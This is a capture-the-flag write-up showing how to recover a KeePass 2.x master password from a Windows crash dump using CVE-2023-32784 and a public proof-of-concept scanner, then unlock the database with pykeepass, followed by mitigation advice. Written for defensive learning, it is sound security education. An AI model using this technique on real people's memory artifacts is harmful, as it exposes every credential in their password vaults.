# MasterKee

`Windows` • `Memory Forensics / KeePass` • `15 pts`

## TL;DR

Recognize a Windows process crash dump from KeePass 2.X, exploit **CVE-2023-32784** (a memory-residue flaw in KeePass's custom password textbox control) to reconstruct the master password, and use it to unlock `Masterkee.kdbx` and retrieve the flag.

**Master password:** `[REDACTED]`  
**Flag:** `[REDACTED]`

---

## Challenge Description

> A colleague set up a useful system on his new machine.
> He's confident he's the only one who can access it, thanks to what he knows — but you want to show him that anyone could access it without him even being there.
> Your challenge: prove you're capable of much more than he imagines.

**Files:** `Masterkee.kdbx`, `MasterKee.DMP`

**Context:** A KeePass password database and a memory artifact from the machine that was running it.

---

## Recon

### Step 1 — Identify the files

```bash
file Masterkee.kdbx MasterKee.DMP
```

```text
Masterkee.kdbx: Keepass password database 2.x KDBX
MasterKee.DMP:  Mini DuMP crash report, 17 streams, Sat Feb 10 18:33:12 2024, 0x421826 type
```

A `.kdbx` paired with a Windows **MiniDump** — the format produced when creating a dump of a running process — strongly suggests targeting KeePass process memory rather than cracking the database.

### Step 2 — Recognize the relevant vulnerability

KeePass 2.X implements its own password entry control, `SecureTextBoxEx`, instead of using the OS-native masked textbox. **CVE-2023-32784**, disclosed in 2023 and fixed in KeePass 2.54, showed that each character typed into the control can leave a leftover string in .NET memory.

For the word `Password`, residues such as:

```text
•a
••s
•••s
••••w
•••••o
••••••r
•••••••d
```

may remain in memory, where `•` is the masking glyph `U+25CF`. The process dump, `pagefile.sys`, `hiberfil.sys`, or another memory artifact can therefore reveal almost the entire password.

This vulnerability recovers the complete password except the first character(s) and may require a small semantic or candidate-list guess.

---

## Exploitation

### Step 1 — Obtain a CVE-2023-32784 scanner

```bash
git clone https://github.com/CMEPW/keepass-dump-masterkey.git
```

The proof-of-concept scans a binary dump for repeated `0xCF 0x25` UTF-16LE masking glyphs followed by a printable character and null byte.

### Step 2 — Run it against the crash dump

```bash
python3 poc.py MasterKee.DMP
```

```text
Possible password: ●[REDACTED]
Possible password: ●[REDACTED]
Possible password: ●[REDACTED]
Possible password: ●[REDACTED]
...
```

The scanner candidates agree on every character after the ambiguous first character. The first typed character never has a matching masked-prefix residue, so it must be reconstructed from the candidate list.

### Step 3 — Resolve the missing character

The candidate list contains a semantically coherent password when the first character is reconstructed correctly. The remaining candidates form non-meaningful variants.

### Step 4 — Unlock the database

```python
from pykeepass import PyKeePass

kp = PyKeePass(
    "Masterkee.kdbx",
    password="[REDACTED]",
)

for entry in kp.entries:
    print(entry.group.name, entry.title, entry.password)
```

```text
Notes | Flag | [REDACTED]
```

The `Notes` group's `Flag` entry contains the challenge flag.

---

## Impact & Mitigation

### Real-World Implications

| Weakness | Impact |
|----------|--------|
| **CWE-316** | Sensitive master-password residues remain cleartext in process memory |
| **CWE-212** | Sensitive residues may be copied into crash dumps, pagefiles or hibernation files |
| **CWE-522** | A vault's master secret can be recovered without password cracking |

**Attack Scenarios:**

1. **Offline memory-artifact analysis**: an attacker needs only a crash dump, pagefile or hibernation file, not code execution in the live KeePass process.
2. **Recovery after the database is locked or the application closes**: the residue is created when the password is typed and may remain in captured memory even after later state changes.
3. **Vault-wide compromise**: recovering the master password defeats the encryption for every credential in the database.

**Why this matters:**

- Custom password controls can introduce memory-residue weaknesses not present in native OS controls.
- Any memory artifact should be treated as potentially as sensitive as the credentials held when it was captured.
- A password manager's whole security model collapses if the single master secret is disclosed.

---

### Secure Practices

**❌ NEVER rely on this (KeePass 2.X prior to 2.54):**

```text
KeePass 2.53.1 or earlier with crash dumps, pagefiles or hibernation data
stored without sufficient protection.
```

**✅ DO this instead:**

**Option 1: Update KeePass**

```text
KeePass >= 2.54 fixes CVE-2023-32784.
```

**Option 2: Rotate the master password after exposure**

```text
A master password typed into an affected KeePass version should be considered
potentially recoverable and should be rotated if memory artifacts may have been captured.
```

**Option 3: Harden memory artifact handling**

```text
Disable or encrypt the pagefile, restrict hibernation data, and control crash-dump generation
on systems that hold sensitive vaults.
```

**Best Practices:**

1. Keep password managers and security-sensitive software updated.
2. Treat crash dumps, pagefiles and hibernation files as sensitive data and encrypt or restrict access.
3. Prefer or evaluate password managers using secure platform-native controls where platform guarantees matter.
4. Rotate the vault master password immediately if affected memory may have been disclosed.

---

## Key Takeaways

**Technical Skills:**

- Identified a Windows MiniDump crash report as a process-memory artifact.
- Used a CVE-2023-32784 scanner to search for masked-textbox residue patterns.
- Reconstructed the ambiguous first character from a small candidate set.
- Unlocked a `.kdbx` database with `pykeepass` and extracted the flag.

**Windows / KeePass Concepts:**

- KeePass 2.X's custom `SecureTextBoxEx` control can leave nearly the entire password in .NET string residues.
- The flaw can structurally limit reconstruction to a few guesses for the first character.
- A process-level crash dump can be sufficient to compromise a password manager when its master password was recently entered.

---

## References

- [CVE-2023-32784 — NVD entry](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [vdohney/keepass-password-dumper — original PoC and write-up](https://github.com/vdohney/keepass-password-dumper)
- [CMEPW/keepass-dump-masterkey — Python implementation](https://github.com/CMEPW/keepass-dump-masterkey)
- [KeePass 2.54 release notes](https://keepass.info/news/n230603_2.54.html)
- [CWE-316: Cleartext Storage of Sensitive Information in Memory](https://cwe.mitre.org/data/definitions/316.html)
- [CWE-212: Improper Removal of Sensitive Information Before Storage or Transfer](https://cwe.mitre.org/data/definitions/212.html)
- [CWE-522: Insufficiently Protected Credentials](https://cwe.mitre.org/data/definitions/522.html)
